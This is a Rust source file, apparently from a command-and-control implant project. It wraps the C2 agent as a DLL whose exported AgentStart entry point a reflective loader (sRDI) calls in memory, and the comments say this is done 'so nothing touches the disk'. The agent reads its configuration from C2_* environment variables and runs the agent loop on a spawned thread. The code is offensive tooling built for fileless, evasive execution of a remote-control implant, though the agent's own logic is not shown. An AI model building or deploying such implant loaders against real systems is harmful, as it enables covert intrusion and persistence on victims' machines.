//! Reflective-launch wrapper: the agent as a DLL.
//!
//! sRDI maps this image in memory and calls `AgentStart`, so nothing touches
//! the disk. Configuration comes from the C2_* environment variables.

use clap::Parser;

#[derive(Parser)]
struct Cli {
    #[command(flatten)]
    args: c2_agent::AgentArgs,
}

/// Entry point invoked by the reflective loader.
#[no_mangle]
pub extern "system" fn AgentStart() -> u32 {
    std::thread::spawn(|| {
        let runtime = match tokio::runtime::Builder::new_multi_thread()
            .enable_all()
            .build()
        {
            Ok(runtime) => runtime,
            Err(_) => return,
        };
        let args = Cli::parse_from(["c2-agent"]).args;
        runtime.block_on(c2_agent::run(args));
    });
    0
}
